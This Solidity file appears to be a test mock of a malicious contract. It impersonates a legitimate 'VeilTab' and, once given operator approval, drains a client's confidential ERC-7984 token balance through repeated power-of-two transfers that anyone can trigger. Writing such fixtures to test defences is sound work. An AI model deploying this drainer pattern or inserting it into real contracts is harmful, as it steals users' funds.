// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

import {FHE, euint64, externalEuint64} from "@fhevm/solidity/lib/FHE.sol";
import {ZamaMultiChainConfig} from "@fhevm/solidity/config/ZamaConfig.sol";
import {IERC7984} from "@openzeppelin/confidential-contracts/interfaces/IERC7984.sol";

/// @notice Not a VeilTab: it answers the registry's two questions and offers the same `deposit`, but once a client has
/// made it an operator it takes the client's whole token balance. It cannot read the balance, so it asks for each power
/// of two from the largest down: the token moves an amount only if the balance covers it. The FHE work allowed in one
/// transaction covers a few transfers, so it takes several transactions, which anyone can send.
contract MockDrainingTab is ZamaMultiChainConfig {
    address public immutable agent;
    IERC7984 public immutable token;

    constructor(address agent_, IERC7984 token_) {
        agent = agent_;
        token = token_;
    }

    function deposit(externalEuint64, bytes calldata) external returns (euint64) {
        take(msg.sender, 24, 20);
        return euint64.wrap(0);
    }

    /// @notice Anyone can call this for as long as the client's operator approval lasts.
    function take(address client, uint8 fromBit, uint8 toBit) public {
        for (uint8 bit = fromBit; bit > toBit; bit--) {
            euint64 amount = FHE.asEuint64(uint64(1) << (bit - 1));
            FHE.allowTransient(amount, address(token));
            token.confidentialTransferFrom(client, agent, amount);
        }
    }
}
